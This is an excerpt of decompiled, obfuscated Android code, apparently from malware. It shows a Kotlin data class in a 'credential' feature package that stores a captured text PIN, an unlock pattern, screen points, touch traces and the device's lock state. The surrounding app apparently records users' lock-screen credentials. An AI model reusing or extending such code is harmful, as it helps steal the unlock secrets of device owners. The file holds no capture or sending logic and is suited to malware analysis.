    @Metadata(d1 = {"\u0000<\n\u0002\u0018\u0002\n\u0002\u0010\u0000\n\u0002\u0010\u000e\n\u0002\b\u0002\n\u0002\u0010 \n\u0002\u0010\b\n\u0000\n\u0002\u0018\u0002\n\u0000\n\u0002\u0010\u000b\n\u0000\n\u0002\u0010\t\n\u0000\n\u0002\u0018\u0002\n\u0002\b\u0002\n\u0002\u0010\u0007\n\u0002\b*\b\u0086\b\u0018\u00002\u00020\u0001B{\u0012\u0006\u0010\u0003\u001a\u00020\u0002\u0012\b\u0010\u0004\u001a\u0004\u0018\u00010\u0002\u0012\u000e\u0010\u0007\u001a\n\u0012\u0004\u0012\u00020\u0006\u0018\u00010\u0005\u0012\u0010\b\u0002\u0010\t\u001a\n\u0012\u0004\u0012\u00020\b\u0018\u00010\u0005\u0012\u0006\u0010\u000b\u001a\u00020\n\u0012\u0006\u0010\r\u001a\u00020\f\u0012\n\b\u0002\u0010\u000f\u001a\u0004\u0018\u00010\u000e\u0012\n\b\u0002\u0010\u0010\u001a\u0004\u0018\u00010\u000e\u0012\u0016\b\u0002\u0010\u0012\u001a\u0010\u0012\n\u0012\b\u0012\u0004\u0012\u00020\u00110\u0005\u0018\u00010\u0005¢\u0006\u0004\b\u0013\u0010\u0014J\u0010\u0010\u0015\u001a\u00020\u0002HÆ\u0003¢\u0006\u0004\b\u0015\u0010\u0016J\u0012\u0010\u0017\u001a\u0004\u0018\u00010\u0002HÆ\u0003¢\u0006\u0004\b\u0017\u0010\u0016J\u0018\u0010\u0018\u001a\n\u0012\u0004\u0012\u00020\u0006\u0018\u00010\u0005HÆ\u0003¢\u0006\u0004\b\u0018\u0010\u0019J\u0018\u0010\u001a\u001a\n\u0012\u0004\u0012\u00020\b\u0018\u00010\u0005HÆ\u0003¢\u0006\u0004\b\u001a\u0010\u0019J\u0010\u0010\u001b\u001a\u00020\nHÆ\u0003¢\u0006\u0004\b\u001b\u0010\u001cJ\u0010\u0010\u001d\u001a\u00020\fHÆ\u0003¢\u0006\u0004\b\u001d\u0010\u001eJ\u0012\u0010\u001f\u001a\u0004\u0018\u00010\u000eHÆ\u0003¢\u0006\u0004\b\u001f\u0010 J\u0012\u0010!\u001a\u0004\u0018\u00010\u000eHÆ\u0003¢\u0006\u0004\b!\u0010 J\u001e\u0010\"\u001a\u0010\u0012\n\u0012\b\u0012\u0004\u0012\u00020\u00110\u0005\u0018\u00010\u0005HÆ\u0003¢\u0006\u0004\b\"\u0010\u0019J\u008e\u0001\u0010#\u001a\u00020\u00002\b\b\u0002\u0010\u0003\u001a\u00020\u00022\n\b\u0002\u0010\u0004\u001a\u0004\u0018\u00010\u00022\u0010\b\u0002\u0010\u0007\u001a\n\u0012\u0004\u0012\u00020\u0006\u0018\u00010\u00052\u0010\b\u0002\u0010\t\u001a\n\u0012\u0004\u0012\u00020\b\u0018\u00010\u00052\b\b\u0002\u0010\u000b\u001a\u00020\n2\b\b\u0002\u0010\r\u001a\u00020\f2\n\b\u0002\u0010\u000f\u001a\u0004\u0018\u00010\u000e2\n\b\u0002\u0010\u0010\u001a\u0004\u0018\u00010\u000e2\u0016\b\u0002\u0010\u0012\u001a\u0010\u0012\n\u0012\b\u0012\u0004\u0012\u00020\u00110\u0005\u0018\u00010\u0005HÆ\u0001¢\u0006\u0004\b#\u0010$J\u0010\u0010%\u001a\u00020\u0002HÖ\u0001¢\u0006\u0004\b%\u0010\u0016J\u0010\u0010&\u001a\u00020\u0006HÖ\u0001¢\u0006\u0004\b&\u0010'J\u001a\u0010)\u001a\u00020\n2\b\u0010(\u001a\u0004\u0018\u00010\u0001HÖ\u0003¢\u0006\u0004\b)\u0010*R\u0017\u0010\u0003\u001a\u00020\u00028\u0006¢\u0006\f\n\u0004\b\u0015\u0010+\u001a\u0004\b,\u0010\u0016R$\u0010\u0004\u001a\u0004\u0018\u00010\u00028\u0006@\u0006X\u0086\u000e¢\u0006\u0012\n\u0004\b\u0017\u0010+\u001a\u0004\b-\u0010\u0016\"\u0004\b.\u0010/R\u001f\u0010\u0007\u001a\n\u0012\u0004\u0012\u00020\u0006\u0018\u00010\u00058\u0006¢\u0006\f\n\u0004\b\u0018\u00100\u001a\u0004\b1\u0010\u0019R\u001f\u0010\t\u001a\n\u0012\u0004\u0012\u00020\b\u0018\u00010\u00058\u0006¢\u0006\f\n\u0004\b\u001a\u00100\u001a\u0004\b2\u0010\u0019R\u0017\u0010\u000b\u001a\u00020\n8\u0006¢\u0006\f\n\u0004\b\u001b\u00103\u001a\u0004\b4\u0010\u001cR\u0017\u0010\r\u001a\u00020\f8\u0006¢\u0006\f\n\u0004\b\u001d\u00105\u001a\u0004\b6\u0010\u001eR\u0019\u0010\u000f\u001a\u0004\u0018\u00010\u000e8\u0006¢\u0006\f\n\u0004\b\u001f\u00107\u001a\u0004\b8\u0010 R\u0019\u0010\u0010\u001a\u0004\u0018\u00010\u000e8\u0006¢\u0006\f\n\u0004\b!\u00107\u001a\u0004\b9\u0010 R%\u0010\u0012\u001a\u0010\u0012\n\u0012\b\u0012\u0004\u0012\u00020\u00110\u0005\u0018\u00010\u00058\u0006¢\u0006\f\n\u0004\b\"\u00100\u001a\u0004\b:\u0010\u0019¨\u0006;"}, d2 = {"Lcom/wave/zero/flow/features/credential/aatfw$aatfw;", BuildConfig.FLAVOR, BuildConfig.FLAVOR, "cipherGradeCode", "textCipher", BuildConfig.FLAVOR, BuildConfig.FLAVOR, "patternCipher", "Landroid/graphics/Point;", "patternScreenPoints", BuildConfig.FLAVOR, "isLocked", BuildConfig.FLAVOR, "captureTime", "Landroid/graphics/Rect;", "boundsInScreen", "boundsInParent", BuildConfig.FLAVOR, "touchCipher", "<init>", "(Ljava/lang/String;Ljava/lang/String;Ljava/util/List;Ljava/util/List;ZJLandroid/graphics/Rect;Landroid/graphics/Rect;Ljava/util/List;)V", "aatfw", "()Ljava/lang/String;", "abwuff", "acgpossk", "()Ljava/util/List;", "adwzbugqk", "afiwz", "()Z", "afsjusblk", "()J", "afx", "()Landroid/graphics/Rect;", "agdkcbl", "ahdpsbxig", "ahf", "(Ljava/lang/String;Ljava/lang/String;Ljava/util/List;Ljava/util/List;ZJLandroid/graphics/Rect;Landroid/graphics/Rect;Ljava/util/List;)Lcom/wave/zero/flow/features/credential/aatfw$aatfw;", "toString", "hashCode", "()I", "other", "equals", "(Ljava/lang/Object;)Z", "Ljava/lang/String;", "ajtwyktop", "ap", "atann", "(Ljava/lang/String;)V", "Ljava/util/List;", "aklt", "anhzavru", "Z", "aqgh", "J", "ajquo", "Landroid/graphics/Rect;", "ajlywc", "ajdxikfuw", "apnge", "app_release"}, k = 1, mv = {2, 0, 0}, xi = 48)
    public static final /* data */ class C0001aatfw {

        /* JADX INFO: renamed from: aatfw, reason: from kotlin metadata */
        private final String cipherGradeCode;

        /* JADX INFO: renamed from: abwuff, reason: from kotlin metadata */
        private String textCipher;

        /* JADX INFO: renamed from: acgpossk, reason: from kotlin metadata */
        private final List<Integer> patternCipher;

        /* JADX INFO: renamed from: adwzbugqk, reason: from kotlin metadata */
        private final List<Point> patternScreenPoints;

        /* JADX INFO: renamed from: afiwz, reason: from kotlin metadata */
        private final boolean isLocked;

        /* JADX INFO: renamed from: afsjusblk, reason: from kotlin metadata */
        private final long captureTime;

        /* JADX INFO: renamed from: afx, reason: from kotlin metadata */
        private final Rect boundsInScreen;

        /* JADX INFO: renamed from: agdkcbl, reason: from kotlin metadata */
        private final Rect boundsInParent;

        /* JADX INFO: renamed from: ahdpsbxig, reason: from kotlin metadata */
        private final List<List<Float>> touchCipher;

        /* JADX WARN: Multi-variable type inference failed */
        public C0001aatfw(String cipherGradeCode, String str, List<Integer> list, List<? extends Point> list2, boolean z2, long j, Rect rect, Rect rect2, List<? extends List<Float>> list3) {
            Intrinsics.checkNotNullParameter(cipherGradeCode, "cipherGradeCode");
            this.cipherGradeCode = cipherGradeCode;
            this.textCipher = str;
            this.patternCipher = list;
            this.patternScreenPoints = list2;
            this.isLocked = z2;
            this.captureTime = j;
            this.boundsInScreen = rect;
            this.boundsInParent = rect2;
            this.touchCipher = list3;
        }

        /* JADX WARN: Multi-variable type inference failed */
        public static /* synthetic */ C0001aatfw aitdjevuve(C0001aatfw c0001aatfw, String str, String str2, List list, List list2, boolean z2, long j, Rect rect, Rect rect2, List list3, int i, Object obj) {
            if ((i & 1) != 0) {
                str = c0001aatfw.cipherGradeCode;
            }
            if ((i & 2) != 0) {
                str2 = c0001aatfw.textCipher;
            }
            if ((i & 4) != 0) {
                list = c0001aatfw.patternCipher;
            }
            if ((i & 8) != 0) {
                list2 = c0001aatfw.patternScreenPoints;
            }
            if ((i & 16) != 0) {
                z2 = c0001aatfw.isLocked;
            }
            if ((i & 32) != 0) {
                j = c0001aatfw.captureTime;
            }
            if ((i & 64) != 0) {
                rect = c0001aatfw.boundsInScreen;
            }
            if ((i & 128) != 0) {
                rect2 = c0001aatfw.boundsInParent;
            }
            if ((i & 256) != 0) {
                list3 = c0001aatfw.touchCipher;
            }
            List list4 = list3;
            Rect rect3 = rect;
            long j2 = j;
            List list5 = list2;
            boolean z3 = z2;
            List list6 = list;
            return c0001aatfw.ahf(str, str2, list6, list5, z3, j2, rect3, rect2, list4);
        }

        /* JADX INFO: renamed from: aatfw, reason: from getter */
        public final String getCipherGradeCode() {
            return this.cipherGradeCode;
        }

        /* JADX INFO: renamed from: abwuff, reason: from getter */
        public final String getTextCipher() {
            return this.textCipher;
        }

        public final List<Integer> acgpossk() {
            return this.patternCipher;
        }

        public final List<Point> adwzbugqk() {
            return this.patternScreenPoints;
        }

        /* JADX INFO: renamed from: afiwz, reason: from getter */
        public final boolean getIsLocked() {
            return this.isLocked;
        }

        /* JADX INFO: renamed from: afsjusblk, reason: from getter */
        public final long getCaptureTime() {
            return this.captureTime;
        }

        /* JADX INFO: renamed from: afx, reason: from getter */
        public final Rect getBoundsInScreen() {
            return this.boundsInScreen;
        }

        /* JADX INFO: renamed from: agdkcbl, reason: from getter */
        public final Rect getBoundsInParent() {
            return this.boundsInParent;
        }

        public final List<List<Float>> ahdpsbxig() {
            return this.touchCipher;
        }

        public final C0001aatfw ahf(String cipherGradeCode, String textCipher, List<Integer> patternCipher, List<? extends Point> patternScreenPoints, boolean isLocked, long captureTime, Rect boundsInScreen, Rect boundsInParent, List<? extends List<Float>> touchCipher) {
            Intrinsics.checkNotNullParameter(cipherGradeCode, "cipherGradeCode");
            return new C0001aatfw(cipherGradeCode, textCipher, patternCipher, patternScreenPoints, isLocked, captureTime, boundsInScreen, boundsInParent, touchCipher);
        }

        public final Rect ajdxikfuw() {
            return this.boundsInParent;
        }

        public final Rect ajlywc() {
            return this.boundsInScreen;
        }

        public final long ajquo() {
            return this.captureTime;
        }

        public final String ajtwyktop() {
            return this.cipherGradeCode;
        }

        public final List<Integer> aklt() {
            return this.patternCipher;
        }

        public final List<Point> anhzavru() {
            return this.patternScreenPoints;
        }

        public final String ap() {
            return this.textCipher;
        }

        public final List<List<Float>> apnge() {
            return this.touchCipher;
        }

        public final boolean aqgh() {
            return this.isLocked;
        }

        public final void atann(String str) {
            this.textCipher = str;
        }

        public boolean equals(Object other) {
            if (this == other) {
                return true;
            }
            if (!(other instanceof C0001aatfw)) {
                return false;
            }
            C0001aatfw c0001aatfw = (C0001aatfw) other;
            return Intrinsics.areEqual(this.cipherGradeCode, c0001aatfw.cipherGradeCode) && Intrinsics.areEqual(this.textCipher, c0001aatfw.textCipher) && Intrinsics.areEqual(this.patternCipher, c0001aatfw.patternCipher) && Intrinsics.areEqual(this.patternScreenPoints, c0001aatfw.patternScreenPoints) && this.isLocked == c0001aatfw.isLocked && this.captureTime == c0001aatfw.captureTime && Intrinsics.areEqual(this.boundsInScreen, c0001aatfw.boundsInScreen) && Intrinsics.areEqual(this.boundsInParent, c0001aatfw.boundsInParent) && Intrinsics.areEqual(this.touchCipher, c0001aatfw.touchCipher);
        }

        public int hashCode() {
            int iHashCode = this.cipherGradeCode.hashCode() * 31;
            String str = this.textCipher;
            int iHashCode2 = (iHashCode + (str == null ? 0 : str.hashCode())) * 31;
            List<Integer> list = this.patternCipher;
            int iHashCode3 = (iHashCode2 + (list == null ? 0 : list.hashCode())) * 31;
            List<Point> list2 = this.patternScreenPoints;
            int iHashCode4 = (Long.hashCode(this.captureTime) + ((Boolean.hashCode(this.isLocked) + ((iHashCode3 + (list2 == null ? 0 : list2.hashCode())) * 31)) * 31)) * 31;
            Rect rect = this.boundsInScreen;
            int iHashCode5 = (iHashCode4 + (rect == null ? 0 : rect.hashCode())) * 31;
            Rect rect2 = this.boundsInParent;
            int iHashCode6 = (iHashCode5 + (rect2 == null ? 0 : rect2.hashCode())) * 31;
            List<List<Float>> list3 = this.touchCipher;
            return iHashCode6 + (list3 != null ? list3.hashCode() : 0);
        }

        public String toString() {
            String str = this.cipherGradeCode;
            String str2 = this.textCipher;
            List<Integer> list = this.patternCipher;
            List<Point> list2 = this.patternScreenPoints;
            boolean z2 = this.isLocked;
            long j = this.captureTime;
            Rect rect = this.boundsInScreen;
            Rect rect2 = this.boundsInParent;
            List<List<Float>> list3 = this.touchCipher;
            StringBuilder sbAjquo = AbstractC0475jj.ajquo("InternalCipher(cipherGradeCode=", str, ", textCipher=", str2, ", patternCipher=");
            sbAjquo.append(list);
            sbAjquo.append(", patternScreenPoints=");
            sbAjquo.append(list2);
            sbAjquo.append(", isLocked=");
            sbAjquo.append(z2);
            sbAjquo.append(", captureTime=");
            sbAjquo.append(j);
            sbAjquo.append(", boundsInScreen=");
            sbAjquo.append(rect);
            sbAjquo.append(", boundsInParent=");
            sbAjquo.append(rect2);
            sbAjquo.append(", touchCipher=");
            sbAjquo.append(list3);
            sbAjquo.append(")");
            return sbAjquo.toString();
        }

        public /* synthetic */ C0001aatfw(String str, String str2, List list, List list2, boolean z2, long j, Rect rect, Rect rect2, List list3, int i, DefaultConstructorMarker defaultConstructorMarker) {
            this(str, str2, list, (i & 8) != 0 ? null : list2, z2, j, (i & 64) != 0 ? null : rect, (i & 128) != 0 ? null : rect2, (i & 256) != 0 ? null : list3);
        }
    }
}
